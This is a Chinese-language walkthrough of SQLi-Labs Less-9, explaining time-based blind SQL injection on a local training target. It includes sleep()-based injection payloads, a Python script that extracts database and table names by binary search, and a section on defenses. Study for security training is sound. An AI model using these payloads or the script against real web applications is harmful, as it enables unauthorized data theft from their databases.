# SQLi-Labs Less-9 时间盲注 通关笔记

> L8 还能看出"页面有没有字"。
>
> **L9 连这个都没有了——不管成功失败，页面都是一模一样的一句话。**
>
> 唯一的信号，只剩下响应快慢。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-9 (Blind - Time Based - Single Quotes) |
| 地址 | `http://localhost/sqli-labs/Less-9/` |
| 参数 | `id`（GET） |
| 类型 | 字符型 + **无回显** + **无报错** + **页面无差异** |
| 目标 | 靠响应时间把数据"问"出来 |

---

## 二、它和 Less-8 的区别

### 2.1 源码对比

**L8：**

```php
if($row){
    echo 'You are in...........';
}else{
    //echo 'You are in...........';
    //print_r(mysqli_error($con1));
}
```

**L9：**

```php
if($row){
    echo 'You are in...........';    // 第 37 行
}else{
    echo 'You are in...........';    // 第 45 行，一字不差
}
```

**两个分支输出完全一样。**

### 2.2 差异表

| | L8 | **L9** |
| --- | --- | --- |
| 闭合 | `'` | `'` |
| 有回显位 | 无 | 无 |
| 显示报错 | 无 | 无 |
| **成功/失败页面不同** | ✅ 不同 | ❌ **一样** |
| 唯一信号 | 页面有无字 | **响应时间** |
| 方法 | 布尔盲注 | **时间盲注** |

### 2.3 这一关"盲"到了极致

```
L1~L4：能直接看到数据
L5、L6：看不到数据，但能看到报错
L7：看不到数据，但能写文件
L8：看不到数据，只能看"有没有字"
L9：连"有没有字"都没有，只能看"快慢"
```

---

## 三、实测数据

| payload | 响应时间 | 页面 |
| --- | --- | --- |
| `?id=1` | 0.09s | You are in |
| `?id=1'` | 0.03s | You are in |
| `?id=1' and 1=1 -- ` | 0.02s | You are in |
| `?id=1' and 1=2 -- ` | 0.03s | You are in |
| **`?id=1' and sleep(2) -- `** | **2.05s** | You are in |
| `?id=1' and sleep(0) -- ` | 0.04s | You are in |
| **`?id=1' and if(1=1,sleep(2),0) -- `** | **2.05s** | You are in |
| `?id=1' and if(1=2,sleep(2),0) -- ` | 0.00s | You are in |

**关键观察：**

- 页面**全部**是 `You are in`
- 只有带 `sleep` 的请求变慢
- `and 1=1` / `and 1=2` 时间几乎一样（**这个方法在 L9 失效**）

---

## 四、我的解题步骤

### 步骤 1：正常查询

```
http://localhost/sqli-labs/Less-9/?id=1
```

页面：`You are in...........`

### 步骤 2：加单引号

```
?id=1'
```

页面：**还是一模一样**。

**所以看页面完全没用。**

### 步骤 3：用 sleep 判断闭合

```
?id=1' and sleep(3) --+
```

**盯着浏览器：卡 3 秒 = 闭合成功；秒出 = 闭合失败。**

**这是时间盲注里判断闭合的唯一方法。**

### 步骤 4：确认盲注成立

```
?id=1' and if(1=1,sleep(3),0) --+     →  卡 3 秒（真）
?id=1' and if(1=2,sleep(3),0) --+     →  秒出（假）
```

### 步骤 5：问库名长度

```
?id=1' and if(length(database())=8,sleep(3),0) --+   →  卡 3 秒（真）
?id=1' and if(length(database())=9,sleep(3),0) --+   →  秒出（假）
```

### 步骤 6：问每一位

```
?id=1' and if(ascii(substr(database(),1,1))=115,sleep(3),0) --+
?id=1' and if(ascii(substr(database(),2,1))=101,sleep(3),0) --+
```

**依次问完 8 位，得到 `security`。**

### 步骤 7：后续

**和 L8 完全一样，只是把"看页面"换成"看时间"。**

---

## 五、原理分析

### 5.1 三个函数

| 函数 | 作用 |
| --- | --- |
| `sleep(n)` | 让数据库睡 n 秒 |
| `if(条件, 真时执行, 假时执行)` | 条件分支 |
| `length` / `substr` / `ascii` | 和 L8 一样 |

### 5.2 核心语句

```sql
if(条件, sleep(3), 0)
```

**含义：**

```
条件为真  →  执行 sleep(3)  →  页面卡 3 秒
条件为假  →  执行 0         →  页面立刻返回
```

**这一步把"真假"翻译成了"快慢"。**

### 5.3 为什么不能用 `and 1=1`

```sql
?id=1' and 1=1 --+     →  0.02s
?id=1' and 1=2 --+     →  0.03s
```

**因为页面输出被固定了，`and` 的真假不影响任何可见的东西。**

**必须用 `if(...sleep...)` 主动制造可观测的差异。**

### 5.4 为什么这一关最慢

| 关卡 | 一次请求能获取 |
| --- | --- |
| L1 | 整张表 |
| L5 | 32 字符 |
| L8 | 1 比特（瞬时） |
| **L9** | **1 比特（要等 2~3 秒）** |

**每位字符最多 7 次请求 × 3 秒 = 21 秒。**

**29 位表名 ≈ 10 分钟。**

---

## 六、手工 vs 脚本

### 6.1 手工成本

| 目标 | 位数 | 预估耗时 |
| --- | --- | --- |
| 库名 | 8 | 约 3 分钟 |
| 表名 | 29 | 约 10 分钟 |
| 字段名 | 20 | 约 7 分钟 |
| 数据 | 几十 | **半小时以上** |

### 6.2 脚本

```python
import urllib.request, urllib.parse, time

BASE = "http://localhost/sqli-labs/Less-9/"
DELAY = 2

def check(cond):
    payload = "1' and if(" + cond + ",sleep(%d),0) -- " % DELAY
    url = BASE + "?id=" + urllib.parse.quote(payload)
    t0 = time.time()
    try:
        with urllib.request.urlopen(url, timeout=DELAY + 10) as r:
            r.read()
    except Exception:
        pass
    return (time.time() - t0) >= DELAY

def get_len(expr):
    lo, hi = 0, 300
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"length(({expr})) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

def get_char(expr, pos):
    lo, hi = 31, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"ascii(substr(({expr}),{pos},1)) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def dump(expr, label):
    n = get_len(expr)
    s = "".join(get_char(expr, i) for i in range(1, n + 1))
    print(f"{label} = {s}")

dump("select database()", "库名")
dump("select group_concat(table_name) from information_schema.tables "
     "where table_schema=database()", "表名")
```

### 6.3 建议

| 阶段 | 做不做 |
| --- | --- |
| 手工验证 `and sleep(3)` | ✅ 做，理解原理 |
| 手工验证 `if(1=1,...)` | ✅ 做，确认分支 |
| 手工问完整库名 | ⬜ 可以跳 |
| 脚本跑完 | ✅ 验证结果 |

**手工做前两步就够了，剩下的交给脚本。**

---

## 七、踩坑记录

### 坑 1：以为"页面没变"就是没注入

**L9 的页面永远是 `You are in`。**

**所以"页面没变化"不代表失败——要用时间判断。**

### 坑 2：`and 1=1` / `and 1=2` 在 L9 无效

**这是 L8 的方法，在 L9 完全看不出来。**

**必须换成 `if(条件, sleep(n), 0)`。**

### 坑 3：sleep 秒数设太小

| 秒数 | 风险 |
| --- | --- |
| 0.5s | 和网络抖动混淆 |
| 1s | 勉强 |
| 2~3s | 稳 |

**建议 2~3 秒。**

### 坑 4：`if()` 第三个参数不能省

```sql
-- 正确
if(1=2, sleep(3), 0)

-- 错误（假的时候返回 NULL，可能报错或不返回）
if(1=2, sleep(3))
```

### 坑 5：`--` 后面的空格

| 写法 | 有效性 |
| --- | --- |
| `--+` | ✅ |
| `--%20` | ✅ |
| `--%2B` | ❌ 字面加号 |

**用代码拼 URL 时尤其要注意。**

---

## 八、九关全面对比

### 8.1 一览表

| | L1 | L2 | L3 | L4 | L5 | L6 | L7 | L8 | **L9** |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 闭合 | `'` | 无 | `')` | `")` | `'` | `"` | `'))` | `'` | **`'`** |
| 回显位 | 有 | 有 | 有 | 有 | 无 | 无 | 无 | 无 | **无** |
| 报错 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | 无 | **无** |
| 页面有差异 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | **无** |
| 方法 | union | union | union | union | 盲注 | 盲注 | 写文件 | 布尔 | **时间** |

### 8.2 信号逐级减少

```
L1~L4：数据内容     ← 最富
L5、L6：报错文本 + 有无数据
L7：有无数据 + 文件系统
L8：有无数据（1 bit）
L9：响应时间（1 bit，还要等）
```

### 8.3 方法决策树

```
能直接看到数据吗？
 ├─ 能 → union（L1~L4）
 └─ 不能
     ├─ 有报错吗？
     │   ├─ 有 → 报错注入（L5、L6）
     │   └─ 无
     │       ├─ 页面有差异吗？
     │       │   ├─ 有 → 布尔盲注（L8）
     │       │   └─ 无 → 时间盲注（L9）
     │       └─ 能写文件吗？
     │           └─ 能 → into outfile（L7）
```

### 8.4 一句话记九关

| 关卡 | 一句话 |
| --- | --- |
| L1 | 单引号 |
| L2 | 没有引号 |
| L3 | 单引号 + 括号 |
| L4 | 双引号 + 括号 |
| L5 | 没回显，但有报错 |
| L6 | 没回显 + 双引号 |
| L7 | 往服务器写文件 |
| L8 | 只有"有字/没字" |
| **L9** | **只有"快/慢"** |

---

## 九、防御怎么写

### 9.1 预编译（根本解）

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**`sleep` 进不去 SQL 结构，时间盲注直接失效。**

### 9.2 限制 sleep 类函数

```sql
-- 禁用危险函数（需要额外插件或中间件）
```

**MySQL 本身不能直接禁用 `sleep`，但可以通过：**

| 手段 | 作用 |
| --- | --- |
| WAF | 拦 `sleep(`、`benchmark(` |
| 数据库账号权限 | 限制执行时间 |
| 查询超时 | `max_execution_time` |

### 9.3 查询超时（很实用）

```sql
SET SESSION max_execution_time = 1000;   -- 1 秒
```

**任何查询超过 1 秒就被掐断，`sleep(3)` 直接失败。**

### 9.4 限流 + 监控

**时间盲注要发几百上千次请求，且每次都慢。**

| 手段 | 作用 |
| --- | --- |
| 请求频率限制 | 每分钟 ≤ N 次 |
| 异常慢请求告警 | 大量 2s+ 响应 = 可疑 |
| IP 封禁 | 高频即封 |

**这一条对时间盲注特别有效——因为它天然"慢且多"。**

### 9.5 统一响应时间也是思路

**理论上有一种防御：让所有请求都耗时一致。**

**但实现代价太大（要加固定延迟），实际很少用。**

**更实际的是"限流 + 超时 + 预编译"。**

---

## 十、总结

### 本关要点

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 信号 | **只有响应时间** |
| 关键函数 | `sleep()` + `if()` |
| 判断闭合 | `and sleep(3)` 看是否延迟 |
| 提速 | 二分法 + 脚本 |

### 一句话

> **L9 把"盲"做到了极致：页面永远是同一句话。**
>
> **你唯一能依靠的，是数据库"多想了 3 秒"这个事实。**

### 深度

> **L8 是"看不见"，L9 是"连看不见都看不见"。**
>
> **一个比特的信息，藏在时间里。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [sqli-labs php7 兼容版](https://github.com/happygongzhuo/sqli-labs-php7)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [MySQL: IF 函数](https://dev.mysql.com/doc/refman/8.0/en/flow-control-functions.html)
- [MySQL: SLEEP](https://dev.mysql.com/doc/refman/8.0/en/miscellaneous-functions.html#function_sleep)
